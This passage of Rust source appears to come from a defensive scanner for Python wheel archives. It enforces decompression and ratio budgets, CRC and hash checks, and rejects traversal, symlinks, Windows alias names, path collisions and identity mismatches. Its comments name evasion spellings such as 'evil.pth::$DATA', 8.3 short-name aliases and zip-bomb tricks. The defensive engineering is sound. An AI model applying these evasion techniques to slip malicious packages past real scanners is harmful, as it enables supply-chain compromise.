    inspection.coverage.members_total = layout.total_entries as usize;
    inspection.coverage.members_enumerated = metas.len();
    if entry_count_capped {
        inspection.coverage.gaps.push(CoverageGap {
            location: SubjectLocation::from_path(outer_name),
            kind: CoverageGapKind::EntryCountCapped,
            sha256: None,
        });
    }

    let mut total_uncompressed: u64 = 0;
    let mut total_budget_hit = false;
    // Collected dist-info identity (name/version) for the wheel-identity check.
    let mut metadata_identity: Option<(String, Option<String>)> = None;

    for meta in &metas {
        // An encrypted or symlink member is a HARD structural violation: record it
        // and never attempt to stream its bytes (we would not decrypt, and a
        // symlink member must never be followed).
        if meta.encrypted {
            violations.push(ArchiveViolation::EncryptedMember {
                member: meta.raw_name.clone(),
            });
            continue;
        }
        if meta.is_symlink {
            // Best-effort: read the (short) link target bytes for evidence via the
            // raw reader, capped hard.
            let target = read_symlink_target(&mut archive, meta.index);
            violations.push(ArchiveViolation::SymlinkMember {
                member: meta.raw_name.clone(),
                target,
            });
            continue;
        }

        // A trailing separator must not hide an encrypted entry or a symlink.
        if meta.is_dir {
            inspection.coverage.members_inspected += 1;
            continue;
        }

        // The location for this member uses the SAFE (enclosed) name when we have
        // one, else the raw name; either way the structural checks have flagged an
        // unsafe path already, so this is for evidence/labeling only.
        let member_label = meta
            .enclosed
            .clone()
            .unwrap_or_else(|| meta.raw_name.clone());
        let location = SubjectLocation::member(outer_name, member_label.clone());

        // Undecodable compression: only deflate/store are enabled. Record a
        // coverage gap (NOT a violation) and skip content; we still counted it.
        if !is_supported_compression(meta.compression) {
            inspection.coverage.gaps.push(CoverageGap {
                location,
                kind: CoverageGapKind::UnsupportedCompression,
                sha256: None,
            });
            continue;
        }

        // Every stream outcome debits its real output, including failed probes.
        let remaining_total = limits
            .max_total_uncompressed
            .saturating_sub(total_uncompressed);

        // Total-uncompressed budget reached: stop decompressing further members.
        if total_budget_hit {
            inspection.coverage.gaps.push(CoverageGap {
                location,
                kind: CoverageGapKind::TotalBytesCapped,
                sha256: None,
            });
            continue;
        }

        // Never route on the declared size: inflating it must not let a small
        // member bypass content analysis. Only real output can trigger a cap.
        let kind = classify_member(&member_label);
        let native_location = (kind == ArtifactFileKind::NativeModule).then_some(&location);
        let stream = match archive.by_index(meta.index) {
            Ok(file) => stream_member(
                file,
                limits,
                remaining_total,
                &read_counter,
                native_location,
            ),
            Err(_) => MemberStream::Stopped {
                consumed: 0,
                extra_gap: Some(CoverageGapKind::Unreadable),
            },
        };

        let (consumed, verified_sha256) = match &stream {
            MemberStream::Complete {
                consumed, sha256, ..
            } => (*consumed, Some(sha256)),
            MemberStream::NativeView { consumed, handoff } => {
                let sha256 = match handoff {
                    NativeMemberHandoff::Streaming { sha256, .. }
                    | NativeMemberHandoff::Buffered { sha256, .. } => sha256,
                };
                (*consumed, Some(sha256))
            }
            MemberStream::CrcFailed { consumed, .. } | MemberStream::Stopped { consumed, .. } => {
                (*consumed, None)
            }
        };
        total_uncompressed = total_uncompressed.saturating_add(consumed);
        total_budget_hit = total_uncompressed >= limits.max_total_uncompressed;

        // Both views reached CRC-checked EOF. RECORD and the threat database
        // need the same whole-file identity even when deep parsing was capped.
        // Only the buffered branch below can claim complete inspection.
        if let Some(sha256) = verified_sha256 {
            inspection.files.push(ArtifactFile {
                location: location.clone(),
                size: consumed,
                sha256: sha256.clone(),
                kind,
            });
        }

        let extra_gap = match stream {
            MemberStream::Complete { bytes, sha256, .. } => {
                // A member whose BYTES are themselves a ZIP is a second archive
                // boundary, even when its suffix looks innocuous. We have fully
                // streamed and hashed the member, but have not inspected its
                // descendants under this archive's shared budgets. Record that
                // explicit gap and do not increment `members_inspected`; doing so
                // would turn a deliberately skipped nested archive into a false
                // claim of complete coverage.
                if is_nested_zip_member(&bytes) {
                    inspection.coverage.gaps.push(CoverageGap {
                        location,
                        kind: CoverageGapKind::Unsupported,
                        sha256: Some(sha256),
                    });
                    continue;
                }
                inspection.coverage.members_inspected += 1;

                // Capture dist-info METADATA for the identity check.
                if metadata_identity.is_none() {
                    if let Some(id) = parse_metadata_identity(&member_label, &bytes) {
                        metadata_identity = Some(id);
                    }
                }

                // B8: hand small, security-relevant TEXT members (a startup hook or
                // the dist-info RECORD) to the visitor's text sink for B5/B6 body
                // analysis, before any move of `bytes`. Native members go to the
                // native sink instead. Everything else is already accounted for in
                // `inspection.files`.
                if is_text_member_of_interest(kind, &member_label) {
                    visitor.on_text_member(&location, kind, &bytes);
                }

                // Native member: hand the buffered bytes to B7.
                if kind == ArtifactFileKind::NativeModule {
                    visitor.on_native_member(NativeMemberHandoff::Buffered {
                        location,
                        bytes,
                        sha256,
                    });
                }
                continue;
            }
            MemberStream::CrcFailed { ratio_exceeded, .. } => {
                violations.push(ArchiveViolation::CrcMismatch {
                    member: meta.raw_name.clone(),
                });
                ratio_exceeded.then_some(CoverageGapKind::CompressionRatioExceeded)
            }
            MemberStream::NativeView { handoff, .. } => {
                visitor.on_native_member(handoff);
                None
            }
            MemberStream::Stopped { extra_gap, .. } => extra_gap,
        };

        // A single probe can cross either or both byte limits and trip the
        // ratio guard before a native scan even starts. Each gap can carry a
        // different policy action. Exact equality is not an overrun.
        let member_capped = consumed > limits.max_member_uncompressed;
        let total_capped = consumed > remaining_total;
        let native_truncated = native_location.is_some() && (member_capped || total_capped);
        let mut reasons = [
            native_truncated.then_some(CoverageGapKind::NativeTruncated),
            member_capped.then_some(CoverageGapKind::MemberTooLarge),
            total_capped.then_some(CoverageGapKind::TotalBytesCapped),
            extra_gap,
        ]
        .into_iter()
        .flatten();
        if let Some(last) = reasons.next_back() {
            inspection
                .coverage
                .gaps
                .extend(reasons.map(|kind| CoverageGap {
                    location: location.clone(),
                    kind,
                    sha256: None,
                }));
            inspection.coverage.gaps.push(CoverageGap {
                location,
                kind: last,
                sha256: None,
            });
        }
    }

    // ---- Identity: wheel filename vs dist-info dir vs METADATA ----------------
    if let Some(detail) = check_wheel_identity(outer_name, &metas, metadata_identity.as_ref()) {
        violations.push(ArchiveViolation::IdentityMismatch { detail });
    }

    // ---- Pick the subject and decide the outcome ------------------------------
    inspection.subject = decide_subject(outer_name, outer_sha256, &metas);

    if violations.is_empty() {
        ArchiveOutcome::Accepted(inspection)
    } else {
        ArchiveOutcome::Rejected {
            violations,
            partial: inspection,
        }
    }
}

/// Inspect a wheel from a `Read + Seek` handle with the default [`ArchiveLimits`]
/// and a no-op visitor (for a metadata-only caller that does not consume native
/// handoffs). A thin convenience over [`read_wheel`].
pub fn read_wheel_default<R: Read + Seek>(
    reader: R,
    outer_name: &str,
    outer_sha256: &str,
) -> ArchiveOutcome {
    struct NoopVisitor;
    impl MemberVisitor for NoopVisitor {}
    read_wheel(
        reader,
        outer_name,
        outer_sha256,
        &ArchiveLimits::default(),
        &mut NoopVisitor,
    )
}

/// Whether the on-disk name is a wheel filename. A wheel is `*.whl`; an sdist
/// `*.tar.gz` or anything else is NOT a wheel and is reported as `Unsupported`
/// by the caller (a hardened tar/gzip reader is a separate later design).
pub fn is_wheel_filename(name: &str) -> bool {
    name.to_ascii_lowercase().ends_with(".whl")
}

/// Check the original spelling for Windows aliases and literal `..` segments
/// that normalization might erase, independently of the inspection host.
fn check_member_paths(metas: &[MemberMeta], violations: &mut Vec<ArchiveViolation>) {
    for meta in metas {
        // Windows extraction aliases are checked on the RAW name regardless of host OS.
        if has_windows_path(&meta.raw_name) {
            violations.push(ArchiveViolation::WindowsPathTraversal {
                member: meta.raw_name.clone(),
            });
        }
        // Enclosure alone permits normalization of an internal `..`.
        if meta.enclosed.is_none() || has_dotdot_segment(&meta.raw_name) {
            violations.push(ArchiveViolation::PathTraversal {
                member: meta.raw_name.clone(),
            });
        }
    }
}

/// Detect a path collision: two members whose normalized targets are equal under
/// the platform's path semantics. We normalize for BOTH a case-sensitive and a
/// case-insensitive target, and additionally apply Unicode NFC, so a case-fold or
/// Unicode-normalization collision (one member would overwrite the other on
/// extraction) is caught. The key also applies Win32's trailing-dot/space
/// canonicalization as defense in depth; those aliases are independently rejected
/// by `check_member_paths`. Only members with a safe (enclosed) name participate;
/// an unsafe member is already a traversal violation.
fn check_path_collisions(metas: &[MemberMeta], violations: &mut Vec<ArchiveViolation>) {
    // normalized key -> (index, raw name) of the FIRST member seen for that key.
    // We key the "already seen" decision on the member INDEX, not the raw name, so
    // two SEPARATE members with a byte-identical path are still flagged (an exact
    // duplicate is the strongest collision, and a name-equality guard would wrongly
    // suppress it).
    let mut seen: BTreeMap<String, (usize, String)> = BTreeMap::new();
    for meta in metas {
        if meta.is_dir {
            continue;
        }
        let Some(enclosed) = &meta.enclosed else {
            continue;
        };
        // Case-fold AND Unicode-normalize for the collision key: this catches a
        // plain duplicate, a case-only difference (relevant on a case-insensitive
        // target like macOS/Windows), and a Unicode-normalization difference.
        let key = windows_collision_key(enclosed);
        if let Some((first_index, first_name)) = seen.get(&key) {
            // A DIFFERENT member (different index) collided on this normalized path.
            if *first_index != meta.index {
                violations.push(ArchiveViolation::DuplicatePath {
                    normalized: key.clone(),
                    first: first_name.clone(),
                    second: meta.raw_name.clone(),
                });
            }
        } else {
            seen.insert(key, (meta.index, meta.raw_name.clone()));
        }
    }
}

/// Detect multiple conflicting `.dist-info` roots. A valid wheel has exactly one
/// `<name>-<version>.dist-info/` top-level directory; two distinct ones mean the
/// wheel has no single authoritative metadata identity.
fn check_dist_info_roots(metas: &[MemberMeta], violations: &mut Vec<ArchiveViolation>) {
    let mut roots: Vec<String> = Vec::new();
    for meta in metas {
        let name = meta.enclosed.as_deref().unwrap_or(&meta.raw_name);
        if let Some(root) = dist_info_root(name) {
            if !roots.iter().any(|r| r == &root) {
                roots.push(root);
            }
        }
    }
    if roots.len() > 1 {
        roots.sort();
        violations.push(ArchiveViolation::ConflictingDistInfo { roots });
    }
}

/// The `<name>-<version>.dist-info` top-level directory of a member path, if it is
/// inside one. `pkg-1.0.dist-info/METADATA` -> `Some("pkg-1.0.dist-info")`.
fn dist_info_root(member: &str) -> Option<String> {
    let first = member.split('/').next()?;
    // Case-INsensitive `.dist-info` match: a case-insensitive filesystem (macOS/Windows)
    // installs `EVIL.DIST-INFO/` as the metadata dir, yet a case-sensitive check would miss it
    // - leaving the wheel-identity invariant vacuously satisfied (no root found) so a
    // filename/metadata-distribution mismatch goes undetected. Returns the ORIGINAL-case name
    // (the identity comparison normalizes it per PEP 503).
    if first.to_ascii_lowercase().ends_with(".dist-info") {
        Some(first.to_string())
    } else {
        None
    }
}

/// Check the wheel-identity invariant: the wheel filename's distribution name /
/// version must agree (after PEP 503 normalization) with the `.dist-info`
/// directory name and with the METADATA `Name:`/`Version:` headers. Returns a
/// description of the FIRST disagreement, or `None` if consistent (or if a piece
/// is missing, in which case there is nothing to contradict).
fn check_wheel_identity(
    outer_name: &str,
    metas: &[MemberMeta],
    metadata_identity: Option<&(String, Option<String>)>,
) -> Option<String> {
    let wheel = parse_wheel_filename(outer_name)?;

    // dist-info directory identity, if present.
    let dist_info = metas.iter().find_map(|m| {
        let name = m.enclosed.as_deref().unwrap_or(&m.raw_name);
        dist_info_root(name).and_then(|root| parse_dist_info_dir(&root))
    });

    if let Some((di_name, di_version)) = &dist_info {
        if normalize_project_name(di_name) != normalize_project_name(&wheel.name) {
            return Some(format!(
                "wheel filename name '{}' disagrees with .dist-info directory name '{}'",
                wheel.name, di_name
            ));
        }
        if normalize_version(di_version) != normalize_version(&wheel.version) {
            return Some(format!(
                "wheel filename version '{}' disagrees with .dist-info directory version '{}'",
                wheel.version, di_version
            ));
        }
    }

    if let Some((md_name, md_version)) = metadata_identity {
        if normalize_project_name(md_name) != normalize_project_name(&wheel.name) {
            return Some(format!(
                "wheel filename name '{}' disagrees with METADATA Name '{}'",
                wheel.name, md_name
            ));
        }
        if let Some(md_version) = md_version {
            if normalize_version(md_version) != normalize_version(&wheel.version) {
                return Some(format!(
                    "wheel filename version '{}' disagrees with METADATA Version '{}'",
                    wheel.version, md_version
                ));
            }
        }
    }

    None
}

/// A parsed wheel filename: `name-version-...tags....whl`. Per PEP 427 the first
/// two `-`-separated fields are the distribution name and version (the name's own
/// internal separators are normalized to `_`, so we compare via PEP 503).
struct WheelName {
    name: String,
    version: String,
}

/// Parse `name-version-[build-]pyver-abi-platform.whl` into name + version.
/// Returns `None` for a non-wheel name or one without at least name+version.
fn parse_wheel_filename(filename: &str) -> Option<WheelName> {
    let stem = filename.strip_suffix(".whl").or_else(|| {
        // Case-insensitive `.whl`.
        if filename.to_ascii_lowercase().ends_with(".whl") {
            Some(&filename[..filename.len() - 4])
        } else {
            None
        }
    })?;
    let parts: Vec<&str> = stem.split('-').collect();
    // A wheel has at least name-version-pyver-abi-platform (5 fields), but be
    // lenient: require at least name + version.
    if parts.len() < 2 {
        return None;
    }
    Some(WheelName {
        name: parts[0].to_string(),
        version: parts[1].to_string(),
    })
}

/// Parse a `<name>-<version>.dist-info` directory name into name + version.
fn parse_dist_info_dir(root: &str) -> Option<(String, String)> {
    let stem = root.strip_suffix(".dist-info")?;
    // The LAST `-` splits name from version (a version never contains `-`, but a
    // name can after `_`-normalization; splitting on the last `-` is the wheel
    // convention).
    let idx = stem.rfind('-')?;
    let (name, version) = stem.split_at(idx);
    let version = &version[1..]; // drop the '-'
    if name.is_empty() || version.is_empty() {
        return None;
    }
    Some((name.to_string(), version.to_string()))
}

/// PEP 503 name normalization: lowercase and collapse any run of `-`, `_`, or `.`
/// into a single `-`. So `Foo.Bar_baz` and `foo-bar-baz` compare equal.
///
/// `pub(crate)` so the D5 post-install RECORD check
/// ([`crate::artifact::install::verify_post_install_record`]) scopes its
/// verification to exactly the just-installed distributions using the SAME
/// normalizer the resolver's `name @ file://...` line uses, so a `.dist-info`
/// directory name and an approved distribution name cannot drift apart.
pub(crate) fn normalize_project_name(name: &str) -> String {
    let lowered = name.to_ascii_lowercase();
    let mut out = String::with_capacity(lowered.len());
    let mut prev_sep = false;
    for ch in lowered.chars() {
        if matches!(ch, '-' | '_' | '.') {
            if !prev_sep {
                out.push('-');
                prev_sep = true;
            }
        } else {
            out.push(ch);
            prev_sep = false;
        }
    }
    out.trim_matches('-').to_string()
}

/// Normalize a version for comparison: lowercase, trim, and (because wheel
/// filenames replace `-`/`+`/`!` and other version separators) compare loosely by
/// stripping a leading `v` and normalizing internal `_` to `.` is intentionally
/// NOT done; a wheel filename uses the version verbatim except `-` is illegal in a
/// version, so a simple lowercase trim suffices for the mismatch check.
fn normalize_version(version: &str) -> String {
    version.trim().to_ascii_lowercase()
}

/// Whether a compression method is one this build can decode (only deflate/store
/// are enabled). Anything else cannot be inspected and becomes a coverage gap.
fn is_supported_compression(method: zip::CompressionMethod) -> bool {
    matches!(
        method,
        zip::CompressionMethod::Stored | zip::CompressionMethod::Deflated
    )
}

/// Whether a raw member name has Windows-ambiguous extraction semantics. Wheels
/// are portable artifacts, so these spellings are rejected on every inspection
/// host rather than classified using the current host's filesystem rules.
fn has_windows_path(name: &str) -> bool {
    if name.contains('\\') {
        return true;
    }
    // A UNC path like `\\server\share` is already caught by the backslash check
    // above. A leading `//` is also not a valid relative member path (a wheel
    // member is always relative), so reject it too.
    if name.starts_with("//") {
        return true;
    }
    name.split('/').any(windows_component_is_ambiguous)
}

/// A single path component that Win32 would reject, reinterpret, or alias to a
/// different effective filename. In particular, `evil.pth.`, `evil.pth `, and
/// `evil.pth::$DATA` must never bypass startup-hook classification by resolving to
/// `evil.pth` only after inspection.
fn windows_component_is_ambiguous(component: &str) -> bool {
    if component.is_empty() {
        return false; // leading/doubled separators are handled by enclosed_name/UNC checks
    }
    if component.ends_with(['.', ' ']) {
        return true;
    }
    if component
        .chars()
        .any(|ch| ch <= '\u{1f}' || matches!(ch, '<' | '>' | ':' | '"' | '|' | '?' | '*'))
    {
        return true;
    }
    // NTFS may assign a DOS 8.3 short-name alias to a long filename. A later
    // archive member using that alias addresses the same file on volumes where
    // 8.3 creation is enabled, even though literal-name classification and the
    // collision key see a different component. The exact alias-generation
    // algorithm is volume/order dependent, so do not try to predict it: reject
    // every component shaped like a generated 8.3 alias on every host.
    if looks_like_windows_short_name_alias(component) {
        return true;
    }

    // Win32 device names alias regardless of case and even when followed by an
    // extension (`NUL.txt`, `COM1.py`). Trailing dots/spaces were rejected above,
    // so comparing the stem is sufficient and deterministic.
    let stem = component.split('.').next().unwrap_or(component);
    let upper = stem.to_ascii_uppercase();
    let reserved_port_suffix = |suffix: &str| {
        matches!(
            suffix,
            "0" | "1" | "2" | "3" | "4" | "5" | "6" | "7" | "8" | "9" | "¹" | "²" | "³"
        )
    };
    matches!(
        upper.as_str(),
        "CON" | "PRN" | "AUX" | "NUL" | "CLOCK$" | "CONIN$" | "CONOUT$"
    ) || upper.strip_prefix("COM").is_some_and(reserved_port_suffix)
        || upper.strip_prefix("LPT").is_some_and(reserved_port_suffix)
}

/// Whether `component` has the portable shape of a generated DOS 8.3 alias:
/// an at-most-eight-character stem ending in `~<digits>`, plus an optional
/// at-most-three-character extension. This intentionally accepts a wider prefix
/// alphabet than the generator: false negatives would preserve an overwrite
/// primitive, while the conservative false-positive surface is limited to explicit
/// short-alias-shaped wheel members such as `SITECU~1.PY`.
fn looks_like_windows_short_name_alias(component: &str) -> bool {
    let (stem, extension) = match component.split_once('.') {
        Some((stem, extension)) if !extension.contains('.') => (stem, Some(extension)),
        Some(_) => return false,
        None => (component, None),
    };
    if stem.is_empty()
        || stem.chars().count() > 8
        || extension.is_some_and(|extension| extension.chars().count() > 3)
    {
        return false;
    }
    let Some((prefix, generation)) = stem.rsplit_once('~') else {
        return false;
    };
    !prefix.is_empty()
        && !generation.is_empty()
        && generation.bytes().all(|byte| byte.is_ascii_digit())
}

/// Collision key under the broad portable extraction semantics the reader
/// enforces: Unicode NFC, case-insensitive path components, and Win32's removal
/// of trailing dots/spaces. Alias spellings are rejected separately, but keeping
/// this canonicalization here makes collision evidence honest as well.
pub(crate) fn windows_collision_key(path: &str) -> String {
    use unicode_normalization::UnicodeNormalization;

    path.split('/')
        .map(|component| {
            component
                .trim_end_matches(['.', ' '])
                .nfc()
                .collect::<String>()
                .to_lowercase()
        })
        .collect::<Vec<_>>()
        .join("/")
}

/// Whether a raw member name contains a `..` PATH SEGMENT (between separators, or
/// at either end), independent of normalization. `a/../b` and `..` both match;
/// `a..b` (a `..` inside a name) does not.
fn has_dotdot_segment(name: &str) -> bool {
    name.split(['/', '\\']).any(|seg| seg == "..")
}

/// Whether a completely streamed member opens another ZIP analysis boundary.
/// Byte identity is authoritative: a `.zip`-named text resource is ordinary
/// content, while an extensionless ZIP or PDF-first ZIP polyglot is incomplete
/// unless its descendants are analyzed separately.
fn is_nested_zip_member(bytes: &[u8]) -> bool {
    crate::content_kind::classify_archive_prefix(bytes) == crate::content_kind::ArchiveMagic::Zip
        || crate::content_kind::has_trailing_zip_boundary(bytes)
}

/// Classify an archive member path into the coarse [`ArtifactFileKind`] B5 to B8
/// correlate over. Mirrors the kinds the A3 model defines; a `.pth` is its OWN
/// kind, never a binary blob.
fn classify_member(member: &str) -> ArtifactFileKind {
    let lower = member.to_ascii_lowercase();
    let base = lower.rsplit('/').next().unwrap_or(&lower);

    // dist-info / egg-info metadata. Match on `lower` (case-INsensitive), like every other
    // extension check here: a case-insensitive filesystem treats `EVIL.DIST-INFO/RECORD` as
    // dist-info metadata, so a case-sensitive check would misclassify it as unstructured
    // content and skip the B5-B8 correlation.
    if lower.contains(".dist-info/") || lower.contains(".egg-info/") {
        return ArtifactFileKind::DistInfoMetadata;
    }
    if base.ends_with(".pth") {
        return ArtifactFileKind::PthFile;
    }
    if base.ends_with(".start") {
        return ArtifactFileKind::StartFile;
    }
    if base == "sitecustomize.py" || base == "usercustomize.py" {
        return ArtifactFileKind::SiteCustomize;
    }
    if base.ends_with(".so")
        || base.ends_with(".dylib")
        || base.ends_with(".pyd")
        || base.ends_with(".node")
    {
        return ArtifactFileKind::NativeModule;
    }
    if base.ends_with(".wasm") {
        return ArtifactFileKind::WasmModule;
    }
    if base.ends_with(".py") {
        return ArtifactFileKind::PythonSource;
    }
    if base.ends_with(".sh")
        || base.ends_with(".bash")
        || base.ends_with(".ps1")
        || base.ends_with(".bat")
        || base.ends_with(".cmd")
    {
        return ArtifactFileKind::Script;
    }
    ArtifactFileKind::Other
}

/// Whether a member is a small TEXT member B5/B6 want the bytes of: a startup hook
/// (`.pth`/`.start`/`sitecustomize.py`/`usercustomize.py`) for B6 body analysis, or
/// the `.dist-info/RECORD` for B5 wheel-RECORD verification. A `DistInfoMetadata`
/// member is handed over ONLY when it is the RECORD file (not every metadata file),
/// so the visitor is not flooded with METADATA/WHEEL/entry_points bytes it does not
/// need.
fn is_text_member_of_interest(kind: ArtifactFileKind, member: &str) -> bool {
    match kind {
        ArtifactFileKind::PthFile
        | ArtifactFileKind::StartFile
        | ArtifactFileKind::SiteCustomize => true,
        ArtifactFileKind::DistInfoMetadata => {
            let base = member.rsplit('/').next().unwrap_or(member);
            matches!(base, "RECORD" | "RECORD.jws" | "RECORD.p7s")
        }
        _ => false,
    }
}

/// The result of streaming one member's bytes under the budgets. EVERY variant
/// reports `consumed`: the REAL uncompressed bytes the decompressor produced for
/// this member before the stream finished or was aborted. The caller debits
/// `consumed` against the shared total-uncompressed budget before dispatch, so an
/// aborted member (ratio bomb, budget hit, CRC failure, I/O error) still counts
/// the work it forced, and the total budget can never be bypassed by aborting.
enum MemberStream {
    /// The whole member was read within budget; its bytes and SHA-256. `consumed`
    /// equals `bytes.len()`.
    Complete {
        bytes: Vec<u8>,
        sha256: String,
        consumed: u64,
    },
    /// The decoder rejected the stream or its completed CRC-32 did not match.
    /// An underdeclared size can also trip the ratio guard on the EOF probe.
    CrcFailed { consumed: u64, ratio_exceeded: bool },
    /// Byte limits are determined from `consumed` for every outcome. Only
    /// ratio and I/O stops have an additional gap.
    Stopped {
        consumed: u64,
        extra_gap: Option<CoverageGapKind>,
    },
    /// An oversized native member reached verified EOF on the same decoder.
    NativeView {
        consumed: u64,
        handoff: NativeMemberHandoff,
    },
}

/// Read a member once. A native member that outgrows its analysis buffer
/// continues on the same decoder, CRC and SHA-256 under the remaining total
/// budget. No prefix is ever verified or handed off as a complete member.
fn stream_member<R: Read>(
    mut file: zip::read::ZipFile<'_, R>,
    limits: &ArchiveLimits,
    remaining_total: u64,
    read_counter: &AtomicU64,
    native_location: Option<&SubjectLocation>,
) -> MemberStream {
    let mut crc = flate2::Crc::new();
    let mut hasher = Sha256::new();
    let mut bytes: Vec<u8> = Vec::new();
    let mut native_scan = None;
    let mut buf = [0u8; 64 * 1024];
    let mut total: u64 = 0;
    // Snapshot the underlying-reader byte counter now that the member is open, so the delta
    // measures the COMPRESSED bytes this member actually consumes. The central-directory
    // `compressed_size` is attacker-controlled (inflating it would push the threshold to
    // u64::MAX and disable the guard), so the ratio is computed against this real consumed
    // count, incrementally, in the loop below.
    let compressed_before = read_counter.load(Ordering::Relaxed);
    let member_cap = limits.max_member_uncompressed;
    let max_ratio = limits.max_compression_ratio.max(1);
    let exceeds_ratio = |output: u64| {
        let compressed = read_counter
            .load(Ordering::Relaxed)
            .saturating_sub(compressed_before);
        compressed > 0 && output > compressed.saturating_mul(max_ratio)
    };
    let mut byte_bound = member_cap.min(remaining_total);

    let declared = file.size();
    loop {
        let read = if total < declared {
            let budget_probe = byte_bound.saturating_sub(total).saturating_add(1);
            let len = (buf.len() as u64).min(budget_probe).min(declared - total) as usize;
            file.read(&mut buf[..len])
        } else {
            // Only at the declared boundary: zip 9.10's seekable member
            // reader bounds read_to_end with take(declared - read + 1),
            // here exactly one byte. Unlike read(), it leaves that byte in
            // the destination on a size error. A CRC-only failure at EOF
            // leaves it empty and must not cost another byte.
            let mut probe = Vec::new();
            let eof = file.read_to_end(&mut probe);
            if !probe.is_empty() {
                let consumed = total.saturating_add(probe.len() as u64);
                return MemberStream::CrcFailed {
                    consumed,
                    ratio_exceeded: exceeds_ratio(consumed),
                };
            }
            eof
        };
        let n = match read {
            Ok(0) => break,
            Ok(n) => n,
            Err(e) => {
                // zip reports CRC and size violations as InvalidData, but
                // flate2 can reject malformed DEFLATE as InvalidInput before
                // producing any bytes. Neither is an unreadable-file gap.
                use std::io::ErrorKind;
                let bad_deflate = file.compression() == zip::CompressionMethod::Deflated
                    && e.kind() == ErrorKind::InvalidInput;
                if bad_deflate
                    || matches!(e.kind(), ErrorKind::InvalidData | ErrorKind::UnexpectedEof)
                {
                    return MemberStream::CrcFailed {
                        consumed: total,
                        ratio_exceeded: false,
                    };
                }
                return MemberStream::Stopped {
                    consumed: total,
                    extra_gap: Some(CoverageGapKind::Unreadable),
                };
            }
        };
        total = total.saturating_add(n as u64);
        if exceeds_ratio(total) {
            return MemberStream::Stopped {
                consumed: total,
                extra_gap: Some(CoverageGapKind::CompressionRatioExceeded),
            };
        }
        if total > byte_bound {
            let Some(location) = native_location.filter(|_| total <= remaining_total) else {
                return MemberStream::Stopped {
                    consumed: total,
                    extra_gap: None,
                };
            };

            // Switch once, on the first byte over the member cap. Reuse the
            // buffered prefix for the header and feed it to the scanner before
            // discarding its tail. The next binding limit is the total budget.
            let mut scanner = PrintableScanner::new();
            scanner.feed(&bytes);
            bytes.truncate(NATIVE_HEADER_WINDOW_BYTES as usize);
            bytes.shrink_to(NATIVE_HEADER_WINDOW_BYTES as usize);
            native_scan = Some((location, scanner));
            byte_bound = remaining_total;
        }
        let chunk = &buf[..n];
        crc.update(chunk);
        hasher.update(chunk);
        if let Some((_, scanner)) = &mut native_scan {
            scanner.feed(chunk);
            let remaining = NATIVE_HEADER_WINDOW_BYTES as usize - bytes.len();
            bytes.extend_from_slice(&chunk[..remaining.min(n)]);
        } else {
            bytes.extend_from_slice(chunk);
        }
    }

    // Only a real EOF completes the CRC, including for an empty member. An
    // inflated declared size is not a reason to skip this comparison, nor
    // should a budget or ratio abort compare a prefix to the whole-file CRC.
    if crc.sum() != file.crc32() {
        return MemberStream::CrcFailed {
            consumed: total,
            ratio_exceeded: false,
        };
    }
    let sha256 = hex::encode(hasher.finalize());
    if let Some((location, scanner)) = native_scan {
        return MemberStream::NativeView {
            consumed: total,
            handoff: NativeMemberHandoff::Streaming {
                location: location.clone(),
                sha256,
                size: total,
                header_window: bytes,
                printable_strings: scanner.finish(),
            },
        };
    }
    MemberStream::Complete {
        bytes,
        sha256,
        consumed: total,
    }
}

/// A bounded scanner extracting printable-ASCII runs (length >= 4) from a stream,
/// capping both the number of strings and total captured bytes so a hostile member
/// cannot make the string scan itself a memory DoS.
struct PrintableScanner {
    strings: Vec<String>,
    current: Vec<u8>,
    captured_bytes: usize,
}

impl PrintableScanner {
    /// Max strings retained and max total captured bytes (defense against a member
    /// that is one giant printable run).
    const MAX_STRINGS: usize = 4096;
    const MAX_CAPTURED_BYTES: usize = 1024 * 1024;
    const MIN_RUN: usize = 4;

    fn new() -> Self {
        Self {
            strings: Vec::new(),
            current: Vec::new(),
            captured_bytes: 0,
        }
    }

    fn feed(&mut self, data: &[u8]) {
        for &b in data {
            if (0x20..0x7f).contains(&b) {
                // Bound the IN-PROGRESS run directly against the global cap: count
                // both the bytes already retained and the current run's length, so
                // a single giant printable run with no separator (which never
                // flushes) cannot grow `self.current` without limit. Once the cap
                // is reached we stop appending; bytes beyond it are dropped.
                if self.captured_bytes.saturating_add(self.current.len()) < Self::MAX_CAPTURED_BYTES
                {
                    self.current.push(b);
                }
            } else {
                self.flush_current();
            }
        }
    }

    fn flush_current(&mut self) {
        if self.current.len() >= Self::MIN_RUN && self.strings.len() < Self::MAX_STRINGS {
            if let Ok(s) = String::from_utf8(std::mem::take(&mut self.current)) {
                self.captured_bytes = self.captured_bytes.saturating_add(s.len());
                self.strings.push(s);
            }
        }
        self.current.clear();
    }

    fn finish(mut self) -> Vec<String> {
        self.flush_current();
        self.strings
    }
}

/// Read a symlink member's target bytes (the link target is stored as the member
/// content) via the raw reader, hard-capped to a short length for evidence.
fn read_symlink_target<R: Read + Seek>(archive: &mut zip::ZipArchive<R>, index: usize) -> String {
    const MAX: u64 = 4096;
    let Ok(mut file) = archive.by_index_raw(index) else {
        return String::new();
    };
    let mut buf = Vec::new();
    if file.by_ref().take(MAX).read_to_end(&mut buf).is_err() {
        return String::new();
    }
    String::from_utf8_lossy(&buf).into_owned()
}

/// Parse a `.dist-info/METADATA` member's `Name:`/`Version:` headers, if THIS
/// member is the METADATA file. Returns `(name, Option<version>)`.
fn parse_metadata_identity(member: &str, bytes: &[u8]) -> Option<(String, Option<String>)> {
    // Case-INsensitive match (both `.dist-info/` and the `METADATA` filename vary on a
    // case-insensitive filesystem), mirroring dist_info_root: an `EVIL.DIST-INFO/METADATA`
    // member must still be parsed for the wheel-identity check, not skipped.
    if !member.to_ascii_lowercase().ends_with(".dist-info/metadata") {
        return None;
    }
    let text = String::from_utf8_lossy(bytes);
    let mut name: Option<String> = None;
    let mut version: Option<String> = None;
    for line in text.lines() {
        if line.is_empty() {
            break; // headers end at the first blank line
        }
        if let Some(rest) = line.strip_prefix("Name:") {
            let val = rest.trim();
            if !val.is_empty() {
                name = Some(val.to_string());
            }
        } else if let Some(rest) = line.strip_prefix("Version:") {
            let val = rest.trim();
            if !val.is_empty() {
                version = Some(val.to_string());
            }
        }
    }
    name.map(|n| (n, version))
}

/// Decide the inspection subject. A wheel filename with a parseable identity and a
/// single dist-info root is an [`InspectionSubject::Artifact`]; a wheel name whose
/// dist-info we could read becomes an [`InspectionSubject::InstalledDistribution`]
/// is NOT used here (that is for installed trees, B5); a non-wheel zip is a
/// [`InspectionSubject::GenericArchive`].
fn decide_subject(outer_name: &str, outer_sha256: &str, metas: &[MemberMeta]) -> InspectionSubject {
    if is_wheel_filename(outer_name) {
